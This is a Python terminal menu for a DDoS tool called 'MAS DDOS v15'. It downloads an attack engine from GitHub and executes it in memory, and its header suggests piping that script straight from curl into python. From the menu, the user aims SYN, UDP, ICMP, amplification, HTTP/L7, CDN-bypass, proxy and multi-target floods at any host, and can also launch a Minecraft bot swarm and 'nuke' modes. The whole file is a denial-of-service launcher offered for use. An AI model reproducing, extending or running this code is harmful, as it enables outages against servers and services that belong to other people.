#!/usr/bin/env python3
"""
MAS DDOS v15 — TERMINAL MENU
runs directly from github, no install needed:
  python3 <(curl -s https://raw.githubusercontent.com/itzmasgaming/gui/main/mas_menu.py)
"""

import os, sys, signal, threading, time, socket, types, urllib.request

_ENGINE_URL = "https://raw.githubusercontent.com/itzmasgaming/gui/main/mas_ddos_v15.py"

# ── mock tkinter at sys.modules level — bulletproof, no string patching ───────
def _mock_tkinter():
    """Intercept ALL tkinter imports before the engine loads. GUI never runs."""
    class _Stub(types.ModuleType):
        # any attribute access returns another stub or a no-op callable
        def __getattr__(self, n):
            return _Stub(n)
        def __call__(self, *a, **kw):
            return _Stub("inst")
        def __iter__(self):
            return iter([])
        def __bool__(self):
            return False

    _stub = _Stub("tkinter")
    for mod_name in [
        "tkinter", "tkinter.font", "tkinter.ttk",
        "tkinter.filedialog", "tkinter.messagebox",
        "tkinter.constants", "tkinter.colorchooser",
    ]:
        sys.modules[mod_name] = _stub

_mock_tkinter()   # install BEFORE engine loads

# ── load engine from github into memory ──────────────────────────────────────
def _load_engine():
    OR="\033[38;5;208m"; R="\033[0m"; RD="\033[0;31m"; GR="\033[0;32m"
    _here = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
    for name in ("mas_ddos_v15.py", "mas_ddos_v14.py"):
        local = os.path.join(_here, name)
        if os.path.exists(local):
            print(f"  {GR}[✔]{R} engine: {local}")
            mod = types.ModuleType("mas_ddos_v15")
            exec(compile(open(local).read(), local, "exec"), mod.__dict__)
            sys.modules["mas_ddos_v15"] = mod
            return mod
    print(f"  {OR}[*]{R} fetching engine from github...", end=" ", flush=True)
    try:
        with urllib.request.urlopen(_ENGINE_URL, timeout=30) as r:
            code = r.read().decode()
        if "<html" in code[:200].lower():
            raise ValueError("got HTML — check repo / URL")
        mod = types.ModuleType("mas_ddos_v15")
        exec(compile(code, "mas_ddos_v15.py", "exec"), mod.__dict__)
        sys.modules["mas_ddos_v15"] = mod
        print(f"{GR}done{R}")
        return mod
    except Exception as e:
        print(f"\n  {RD}[✘] engine load failed: {e}{R}")
        sys.exit(1)

_eng = _load_engine()

run_mp_session            = _eng.run_mp_session
run_thr_session           = _eng.run_thr_session
run_bypass_domain_session = _eng.run_bypass_domain_session
run_proxy_flood           = _eng.run_proxy_flood
PROXY_MGR                 = _eng.PROXY_MGR
MC_SWARM                  = _eng.MC_SWARM
_MODE_DESC                = _eng._MODE_DESC
_TCP_MODES                = _eng._TCP_MODES
_UDP_MODES                = _eng._UDP_MODES
_ICMP_MODES               = _eng._ICMP_MODES
_AMP_MODES                = _eng._AMP_MODES
_L7_MODES                 = _eng._L7_MODES
_MC_MODES                 = _eng._MC_MODES
_COMBO_MODES              = _eng._COMBO_MODES
_BYPASS_VECTORS           = _eng._BYPASS_VECTORS

try:
    import psutil; _PSUTIL = True
except ImportError:
    _PSUTIL = False

# ── SIGINT helper ─────────────────────────────────────────────────────────────
# main() ignores SIGINT so Ctrl+C won't accidentally exit the menu.
# Inside every blocking attack loop we temporarily restore it so the user
# can actually stop the attack, then put the ignore back when returning.
from contextlib import contextmanager

@contextmanager
def _ctrlc_enabled():
    """Restore SIGINT to default inside the block, suppress it again on exit."""
    old = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal.default_int_handler)
    try:
        yield
    finally:
        signal.signal(signal.SIGINT, old)

# ── ansi ──────────────────────────────────────────────────────────────────────
R="\033[0m";  OR="\033[38;5;208m";  RD="\033[38;5;196m";  GR="\033[38;5;46m"
CY="\033[38;5;51m"; BL="\033[38;5;27m"; PU="\033[38;5;165m"; YL="\033[38;5;226m"
WH="\033[1;37m"; DG="\033[38;5;240m"; BD="\033[1m"; PK="\033[38;5;198m"
AM="\033[38;5;214m"; MC="\033[38;5;82m"; NK="\033[38;5;196m"

def clr(): os.system("clear")

def banner():
    clr()
    print(f"""{OR}{BD}
  ███╗   ███╗ █████╗ ███████╗
  ████╗ ████║██╔══██╗██╔════╝
  ██╔████╔██║███████║███████╗
  ██║╚██╔╝██║██╔══██║╚════██║
  ██║ ╚═╝ ██║██║  ██║███████║
  ╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝{R}
{DG}  ══════════════════════════════════════════════════════════{R}
{WH}        DDOS v15  |  79+ VECTORS  |  PID GOVERNOR  |  CLI{R}
{DG}  ══════════════════════════════════════════════════════════{R}
""")

def section(title, color=OR):
    print(f"\n{color}{BD}  ── {title} ──{R}")

def opt(num, label, desc="", color=WH):
    num_s = f"{OR}[{str(num):>2}]{R}"
    desc_s = f"  {DG}{desc}{R}" if desc else ""
    print(f"  {num_s}  {color}{BD}{label}{R}{desc_s}")

def ask(prompt, default=None):
    suf = f" [{DG}{default}{R}]" if default is not None else ""
    try:
        v = input(f"\n{OR}  ➤ {WH}{prompt}{suf}: {R}").strip()
        return v if v else (str(default) if default is not None else "")
    except (KeyboardInterrupt, EOFError):
        print(); return str(default) if default is not None else ""

def ask_int(prompt, default):
    try: return int(ask(prompt, default))
    except ValueError: return default

def pause():
    try: input(f"\n{DG}  press enter to continue...{R}")
    except (KeyboardInterrupt, EOFError): pass

def warn(msg): print(f"\n  {RD}[!]{R} {msg}")
def ok(msg):   print(f"\n  {GR}[✔]{R} {msg}")
def info(msg): print(f"\n  {CY}[*]{R} {msg}")

# ── live stats ────────────────────────────────────────────────────────────────
def _on_tick(el, sent, byt, drop, pps, mbps, avg_lat, *_):
    bar_w = 25
    filled = min(int((pps / max(pps, 1)) * bar_w), bar_w)
    bar = f"{OR}{'█' * filled}{DG}{'░' * (bar_w - filled)}{R}"
    sys.stdout.write(
        f"\r  {DG}[{el:>5.0f}s]{R}"
        f"  {CY}pps:{WH}{pps:>9,.0f}{R}"
        f"  {GR}Mbps:{WH}{mbps:>7.2f}{R}"
        f"  {YL}pkts:{WH}{sent:>10,}{R}"
        f"  {RD}drop:{WH}{drop:>5}{R}"
        f"  {bar}"
    )
    sys.stdout.flush()

def _on_done():
    print()
    ok("attack finished")

def _on_crash(e):
    print()
    warn(f"crash: {e}")

# ── common getters ────────────────────────────────────────────────────────────
def get_target():
    raw = ask("Target IP or domain")
    if not raw: return None, None
    # multi-target support (v15)
    targets = [t.strip() for t in raw.split(",")]
    resolved = []
    for t in targets:
        try:
            r = socket.gethostbyname(t)
            if r != t: ok(f"resolved {t} → {r}")
            resolved.append(r)
        except Exception:
            resolved.append(t)
    if len(resolved) > 1:
        # set multi-target in engine
        try: _eng.MULTI_TARGETS[:] = resolved
        except Exception: pass
    port = ask_int("Port", 80)
    return resolved[0], port

def get_threads():  return ask_int("Threads",  512)
def get_duration(): return ask_int("Duration (seconds, 0=infinite)", 60)

def get_intensity():
    print(f"\n  {DG}modes:{R} normal  ultra  ultraplus  max  ultramax  ultramax_plus")
    return ask("Intensity", "normal")

def get_psz():      return ask_int("Payload size (bytes)", 1400)
def get_procs():    return ask_int("Processes", max(1, os.cpu_count() or 4))

def get_adaptive():
    v = ask("Enable PID governor? (y/n)", "n")
    return v.lower() in ("y", "yes")

# ── universal launcher ────────────────────────────────────────────────────────
def run_mode(ip, port, mode, threads, duration, procs=None, psz=1400, adaptive=False):
    procs = procs or max(1, os.cpu_count() or 4)
    max_mode = mode in ("max", "max_v10", "max_v15")
    info(f"{mode.upper()} → {ip}:{port} | {threads}T × {procs}P | {duration}s | adaptive={adaptive}")
    if max_mode:
        warn("MAX MODE — full resource usage, no limits")
    done_ev = threading.Event()
    def _done(): _on_done(); done_ev.set()
    def _crash(e): _on_crash(e); done_ev.set()
    with _ctrlc_enabled():
        try:
            run_mp_session(
                dst_ip=ip, port=port, mode=mode,
                n_proc=procs, n_threads=threads, duration=duration,
                psz=psz, rate=0,
                mc_hold=500, mc_conns=200,
                cpu_peg=max_mode, ram_bomb=max_mode, ram_pct=90,
                on_tick=_on_tick, on_done=_done, on_crash=_crash,
                max_mode=max_mode, adaptive=adaptive,
            )
            timeout = (duration + 10) if duration > 0 else 999999
            done_ev.wait(timeout=timeout)
        except KeyboardInterrupt:
            print(); ok("stopped by user")

# ── mode picker menu (generic) ────────────────────────────────────────────────
def _mode_menu(title, modes, color):
    while True:
        banner()
        section(title, color)
        for i, m in enumerate(modes, 1):
            desc = _MODE_DESC.get(m, "")
            opt(i, m.upper(), desc, color)
        opt(0, "Back", color=DG)
        c = ask("Select")
        if c in ("0", ""): return
        try: idx = int(c) - 1
        except ValueError: continue
        if not (0 <= idx < len(modes)): continue
        mode = modes[idx]
        banner()
        section(f"{title}  ›  {mode.upper()}", color)
        print(f"\n  {DG}{_MODE_DESC.get(mode,'')}{R}")
        ip, port   = get_target()
        if not ip: continue
        threads    = get_threads()
        duration   = get_duration()
        procs      = get_procs()
        psz        = get_psz()
        adaptive   = get_adaptive()
        run_mode(ip, port, mode, threads, duration, procs, psz, adaptive)
        pause()

# ── category menus ────────────────────────────────────────────────────────────
def menu_tcp():    _mode_menu(f"TCP  ({len(_TCP_MODES)} vectors)",   _TCP_MODES,   RD)
def menu_udp():    _mode_menu(f"UDP  ({len(_UDP_MODES)} vectors)",   _UDP_MODES,   BL)
def menu_icmp():   _mode_menu(f"ICMP ({len(_ICMP_MODES)} vectors)",  _ICMP_MODES,  CY)
def menu_amp():    _mode_menu(f"AMP  ({len(_AMP_MODES)} vectors)",   _AMP_MODES,   YL)
def menu_l7():     _mode_menu(f"L7   ({len(_L7_MODES)} vectors)",    _L7_MODES,    PU)
def menu_mc():
    while True:
        banner()
        section("MINECRAFT  —  PROTOCOL VECTORS", MC)
        for i, m in enumerate(_MC_MODES, 1):
            opt(i, m.upper(), _MODE_DESC.get(m, ""), MC)
        section("MINECRAFT  —  BOT SWARM", OR)
        opt(len(_MC_MODES) + 1, "BOT SWARM",
            "bots + UDP/SYN + wave + chat/skin/ver-cycle/storm (full GUI parity)", OR)
        opt(0, "Back", color=DG)
        c = ask("Select")
        if c in ("0", ""): return
        try:
            idx = int(c) - 1
        except ValueError:
            continue
        swarm_idx = len(_MC_MODES)          # 0-based index of BOT SWARM option
        if idx == swarm_idx:
            menu_mc_swarm()
        elif 0 <= idx < len(_MC_MODES):
            mode = _MC_MODES[idx]
            banner()
            section(f"MC  ›  {mode.upper()}", MC)
            print(f"\n  {DG}{_MODE_DESC.get(mode, '')}{R}")
            ip, port = get_target()
            if not ip: continue
            threads  = get_threads()
            duration = get_duration()
            procs    = get_procs()
            psz      = get_psz()
            adaptive = get_adaptive()
            run_mode(ip, port, mode, threads, duration, procs, psz, adaptive)
            pause()


# ── mc bot swarm (full GUI parity) ───────────────────────────────────────────
def _swarm_log(msg, _col=None):
    print(f"  {DG}[MC]{R} {msg}")


def menu_mc_swarm():
    banner()
    section("⛏  MC BOT SWARM  v14  —  full GUI parity", MC)
    info("wave bursts · UDP+SYN · chat spam · skin waste · ver cycle · storm · unlimited names")

    # ── target ────────────────────────────────────────────────────────────────
    host = ask("Target IP or domain")
    if not host: return
    port = ask_int("Port", 25565)

    # ── core params ───────────────────────────────────────────────────────────
    n_bots  = ask_int("Bot count (no cap)", 500)
    hold_ms = ask_int("Hold ms  (how long each bot stays connected)", 2000)

    # ── L3 layer ──────────────────────────────────────────────────────────────
    section("L3 — background flood alongside bots", BL)
    _l3_opts = [
        ("1", "UDP",      "udp",  BL),
        ("2", "SYN",      "syn",  RD),
        ("3", "UDP+SYN",  "both", OR),
        ("4", "Bots only","none", DG),
    ]
    for num, label, _, col in _l3_opts:
        print(f"  {OR}[{num}]{R}  {col}{BD}{label}{R}")
    _l3_pick = ask("Select", "3")
    _l3_map  = {num: val for num, _, val, _ in _l3_opts}
    proto    = _l3_map.get(_l3_pick.strip(), "both")
    udp_thr  = ask_int("UDP threads", 8)              if proto in ("udp", "both") else 0
    syn_thr  = ask_int("SYN threads (root needed)", 4) if proto in ("syn", "both") else 0

    # ── wave engine ───────────────────────────────────────────────────────────
    section("WAVE ENGINE  (0 = flat burst)", OR)
    wave_size   = ask_int("Wave size   (0 = all bots at once)", 0)
    wave_int_ms = ask_int("Wave interval ms  (0 = instant)", 0) if wave_size > 0 else 0

    # ── name pool ─────────────────────────────────────────────────────────────
    section("NAME POOL", CY)
    pool_path = ask("Path to name pool .txt  (blank = autogen)", "")
    name_pool: list = []
    if pool_path and os.path.exists(pool_path):
        try:
            with open(pool_path, "r", errors="ignore") as f:
                name_pool = [ln.strip() for ln in f if ln.strip()]
            ok(f"loaded {len(name_pool)} names from {os.path.basename(pool_path)}")
        except Exception as e:
            warn(f"pool load error: {e}")
    else:
        unlim = ask("Enable unlimited random names? (y/n)", "n")
        if unlim.lower() in ("y", "yes"):
            try: _eng._MC_UNLIMITED = True
            except Exception: pass
            ok("unlimited name mode ON")

    # ── bot flags ─────────────────────────────────────────────────────────────
    section("BOT FLAGS", YL)

    def _flag(label, default="n"):
        return ask(f"{label}? (y/n)", default).lower() in ("y", "yes")

    chat_spam  = _flag("💬 CHAT SPAM  — bots spam chat on join")
    chat_text  = ask("Chat text  (blank = random per-bot)", "") if chat_spam else ""
    skin_waste = _flag("🎨 SKIN WASTE  — resource-pack negotiation to burn CPU")
    ver_cycle  = _flag("🔄 VERSION CYCLE  — cycle all protocol versions")
    storm_mode = _flag("⚡ STORM MODE  — instant reconnect loop (max reconnect pressure)")

    # ── summary / confirm ─────────────────────────────────────────────────────
    banner()
    section("SWARM CONFIG  — confirm", MC)
    flags = []
    if chat_spam:  flags.append("CHAT")
    if skin_waste: flags.append("SKIN")
    if ver_cycle:  flags.append("VER-CYCLE")
    if storm_mode: flags.append("STORM")
    print(f"\n  {MC}target{R}    {WH}{host}:{port}{R}")
    print(f"  {MC}bots{R}      {WH}{n_bots:,}{R}   hold={hold_ms}ms")
    print(f"  {MC}L3{R}        {WH}{proto.upper()}{R}  udp_thr={udp_thr}  syn_thr={syn_thr}")
    print(f"  {MC}wave{R}      {WH}size={wave_size or 'flat'}  interval={wave_int_ms}ms{R}")
    print(f"  {MC}name pool{R} {WH}{len(name_pool)} names{R}"
          f"  {'(unlimited autogen)' if getattr(_eng, '_MC_UNLIMITED', False) else ''}")
    print(f"  {MC}flags{R}     {WH}{' | '.join(flags) or 'standard'}{R}")

    if ask("Launch? (y/n)", "y").lower() not in ("y", "yes"): return

    duration = ask_int("Duration seconds  (0 = infinite, Ctrl+C to stop)", 0)

    # ── launch ────────────────────────────────────────────────────────────────
    info(f"launching swarm → {host}:{port}")
    MC_SWARM.start(
        host, port, n_bots, hold_ms, udp_thr, syn_thr,
        wave_size=wave_size,
        wave_interval_ms=wave_int_ms,
        chat_spam=chat_spam,
        chat_text=chat_text,
        skin_waste=skin_waste,
        ver_cycle=ver_cycle,
        storm_mode=storm_mode,
        name_pool=name_pool,
        log_cb=_swarm_log,
    )

    # ── live stats loop ───────────────────────────────────────────────────────
    start = time.time()
    with _ctrlc_enabled():
        try:
            while True:
                elapsed = time.time() - start
                if duration > 0 and elapsed >= duration:
                    break
                conn, joins, kicks, udp_p, syn_p, fails, chat_c = MC_SWARM.snapshot()
                bps   = MC_SWARM.bots_per_sec()
                bar_w = 20
                filled = min(int((bps / max(bps, 1)) * bar_w), bar_w)
                bar = f"{MC}{'█' * filled}{DG}{'░' * (bar_w - filled)}{R}"
                sys.stdout.write(
                    f"\r  {DG}[{elapsed:>5.0f}s]{R}"
                    f"  {MC}bots/s:{WH}{bps:>6,}{R}"
                    f"  {CY}active:{WH}{conn:>5,}{R}"
                    f"  {GR}joins:{WH}{joins:>7,}{R}"
                    f"  {RD}disc:{WH}{kicks:>5,}{R}"
                    f"  {RD}fail:{WH}{fails:>4,}{R}"
                    f"  {YL}chat:{WH}{chat_c:>6,}{R}"
                    f"  {bar}"
                )
                sys.stdout.flush()
                time.sleep(0.5)
        except KeyboardInterrupt:
            pass

    print()
    MC_SWARM.stop()
    ok("swarm stopped")
    pause()


def menu_combo():  _mode_menu(f"COMBO ({len(_COMBO_MODES)} modes)",  _COMBO_MODES, AM)

# ── multitarget menu ──────────────────────────────────────────────────────────
def menu_multitarget():
    banner()
    section("MULTI-TARGET  (v15)", OR)
    info("enter comma-separated IPs/domains, then pick vector")
    raw = ask("Targets (ip1,ip2,ip3,...)")
    if not raw: return
    targets = [t.strip() for t in raw.split(",") if t.strip()]
    resolved = []
    for t in targets:
        try: r = socket.gethostbyname(t); resolved.append(r); ok(f"{t} → {r}")
        except Exception: resolved.append(t)
    try: _eng.MULTI_TARGETS[:] = resolved
    except Exception: pass
    ok(f"{len(resolved)} targets loaded")
    # pick mode
    print(f"\n  {DG}vector examples: udp / syn / http / blitz / max_v15{R}")
    mode     = ask("Mode", "udp")
    port     = ask_int("Port", 80)
    threads  = get_threads()
    duration = get_duration()
    procs    = get_procs()
    info(f"Multi-target → {resolved} | {mode.upper()} | {port} | {threads}T | {duration}s")
    run_mode(resolved[0], port, mode, threads, duration, procs)
    pause()

# ── proxy menu ────────────────────────────────────────────────────────────────
def menu_proxy():
    banner()
    section("PROXY FLOOD", CY)
    pf = ask("Path to proxy.txt", "proxy.txt")
    if not os.path.exists(pf):
        warn(f"not found: {pf}"); pause(); return
    PROXY_MGR.load(pf)
    proxies = PROXY_MGR.proxies()
    ok(f"loaded {len(proxies)} proxies")
    ip, port = get_target()
    if not ip: return
    thr  = ask_int("Threads per proxy", 10)
    dur  = get_duration()
    print(f"\n  {DG}mode:{R} http / tls / slow")
    mode = ask("Mode", "http")
    info(f"Proxy → {ip}:{port} | {len(proxies)} proxies × {thr}T | {dur}s | {mode}")
    stop_ev = threading.Event()
    def _tick(e, pps, bps, t, *a):
        sys.stdout.write(f"\r  [{e:>5.0f}s]  pps:{pps:>8,}  Mbps:{bps/1e6:>7.2f}  threads:{t:>5}")
        sys.stdout.flush()
    def _done(): print(); ok("done"); stop_ev.set()
    with _ctrlc_enabled():
        try:
            run_proxy_flood(ip, port, mode, thr, stop_ev, on_tick=_tick, on_done=_done)
            if dur > 0: time.sleep(dur); stop_ev.set()
            else:
                while not stop_ev.is_set(): time.sleep(1)
        except KeyboardInterrupt:
            stop_ev.set(); print(); ok("stopped")
    pause()

# ── bypass menu ───────────────────────────────────────────────────────────────
def menu_bypass():
    banner()
    section("DOMAIN BYPASS  (v15 — 18 vectors)", PK)
    bvecs = list(_BYPASS_VECTORS.keys())
    for i, v in enumerate(bvecs, 1):
        opt(i, v, color=PK)
    print(f"\n  {DG}enter numbers comma-separated, or 'all'{R}")
    domain = ask("Domain (e.g. example.com)")
    if not domain: return
    port   = ask_int("Port", 443)
    sel    = ask("Vectors", "all")
    vectors = bvecs if sel.strip().lower() == "all" else \
              [bvecs[int(x)-1] for x in sel.split(",") if x.strip().isdigit() and 0 < int(x) <= len(bvecs)]
    thr  = ask_int("Threads per vector", 50)
    dur  = get_duration()
    info(f"Bypass → {domain}:{port} | {len(vectors)} vectors × {thr}T | {dur}s")
    stop_ev = threading.Event()
    def _tick(e, alive):
        sys.stdout.write(f"\r  [{e:>5.0f}s]  alive:{alive:>5}"); sys.stdout.flush()
    def _done(): print(); ok("done")
    with _ctrlc_enabled():
        try:
            t = threading.Thread(
                target=run_bypass_domain_session,
                args=(domain, port, vectors, thr, stop_ev),
                kwargs={"on_tick": _tick, "on_done": _done, "resolve_interval": 5.0},
                daemon=True
            )
            t.start()
            if dur > 0: time.sleep(dur); stop_ev.set()
            else:
                while not stop_ev.is_set(): time.sleep(1)
        except KeyboardInterrupt:
            stop_ev.set(); print(); ok("stopped")
    pause()

# ── nuke menu ─────────────────────────────────────────────────────────────────
def menu_nuke():
    banner()
    section("☠  NUKE MODES  — NO LIMITS", NK)
    warn("these use 100% CPU + RAM + ALL 79 vectors")
    nuke_modes = ["max", "max_v10", "max_v15"]
    for i, m in enumerate(nuke_modes, 1):
        opt(i, m.upper(), _MODE_DESC.get(m, ""), NK)
    opt(0, "Back", color=DG)
    c = ask("Select")
    if c in ("0", ""): return
    try: mode = nuke_modes[int(c)-1]
    except (ValueError, IndexError): return
    ip, port = get_target()
    if not ip: return
    threads  = get_threads()
    duration = get_duration()
    procs    = get_procs()
    run_mode(ip, port, mode, threads, duration, procs, 65507)
    pause()

# ── settings ──────────────────────────────────────────────────────────────────
def menu_settings():
    banner()
    section("SETTINGS / INFO", DG)
    print(f"\n  python   : {sys.version.split()[0]}")
    print(f"  engine   : v15 ({len(_TCP_MODES)+len(_UDP_MODES)+len(_ICMP_MODES)+len(_AMP_MODES)+len(_L7_MODES)+len(_MC_MODES)} base vectors)")
    print(f"  psutil   : {'yes' if _PSUTIL else 'no'}")
    if _PSUTIL:
        print(f"  cpu      : {psutil.cpu_percent(1):.0f}%  |  cores: {psutil.cpu_count()}")
        print(f"  ram      : {psutil.virtual_memory().percent:.0f}%")
    print(f"  root     : {'YES — all vectors unlocked' if os.geteuid()==0 else 'NO  — raw/ICMP/AMP need root (sudo mas)'}")
    print(f"\n  {DG}notes:{R}")
    print(f"  {DG}• multi-target: enter ip1,ip2,ip3 at any target prompt{R}")
    print(f"  {DG}• proxy.txt: ip:port or socks5://ip:port or http://user:pass@ip:port{R}")
    print(f"  {DG}• PID governor: auto-scales workers to hit CPU target{R}")
    print(f"  {DG}• payload mutator: 6 modes scramble bytes per-send (v15){R}")
    print(f"  {DG}• Ctrl+C stops any running attack{R}")
    pause()

# ── main menu ─────────────────────────────────────────────────────────────────
_MENU = [
    # (label, desc, color, fn)
    ("TCP",           f"{len(_TCP_MODES)} vectors — SYN/ACK/RST/FIN/XMAS/NULL/wscale/synrst/bgprst...", RD,  menu_tcp),
    ("UDP",           f"{len(_UDP_MODES)} vectors — flood/max/spoof/QUIC/frag/GRE/VXLAN...",            BL,  menu_udp),
    ("ICMP",          f"{len(_ICMP_MODES)} vectors — echo/oversized/redirect/TTL/unreach",              CY,  menu_icmp),
    ("AMPLIFICATION", f"{len(_AMP_MODES)} vectors — DNS/NTP/Memcache/RDP/Plex/CoAP/mDNS...",           YL,  menu_amp),
    ("L7 / HTTP",     f"{len(_L7_MODES)} vectors — slow/RUDY/HTTP/TLS/H2/WS/SIP/LDAP/DTLS...",         PU,  menu_l7),
    ("DOMAIN BYPASS", f"{len(_BYPASS_VECTORS)} L7 vectors — CDN bypass, real SNI, DNS torture...",     PK,  menu_bypass),
    ("MINECRAFT",     f"BOT SWARM (wave/chat/skin/storm) + {len(_MC_MODES)} protocol vectors",          MC,  menu_mc),
    ("COMBO MODES",   f"{len(_COMBO_MODES)} combos — blitz/blitz2/stealth/aws_crush/ampall...",        AM,  menu_combo),
    ("MULTI-TARGET",  "fire one vector at comma-separated IP list simultaneously (v15)",                OR,  menu_multitarget),
    ("PROXY FLOOD",   "fire through proxy.txt fleet (socks5/http/auth supported)",                     CY,  menu_proxy),
    ("☠  NUKE",       "max / max_v10 / max_v15 — 100% CPU+RAM, all 79 vectors, no limits",             NK,  menu_nuke),
    ("Settings",      "system info, tips, root status",                                                 DG,  menu_settings),
]

def main():
    signal.signal(signal.SIGINT, lambda s, f: None)
    while True:
        banner()
        cats = [
            ("LAYER 3/4 — NETWORK", RD,  [0, 1, 2, 3]),
            ("LAYER 7 — APPLICATION", PU, [4, 5]),
            ("MINECRAFT",  MC,            [6]),
            ("ADVANCED",   OR,            [7, 8, 9]),
            ("NUKE",       NK,            [10]),
            ("SYSTEM",     DG,            [11]),
        ]
        for title, color, indices in cats:
            section(title, color)
            for i in indices:
                label, desc, col, _ = _MENU[i]
                opt(i + 1, label, desc, col)
        opt(0, "Exit", color=DG)
        print()
        c = ask("Select option")
        if c == "0": sys.exit(0)
        try:
            idx = int(c) - 1
            if 0 <= idx < len(_MENU):
                _MENU[idx][3]()
        except (ValueError, IndexError):
            pass

if __name__ == "__main__":
    import multiprocessing as _mp
    _mp.freeze_support()
    main()
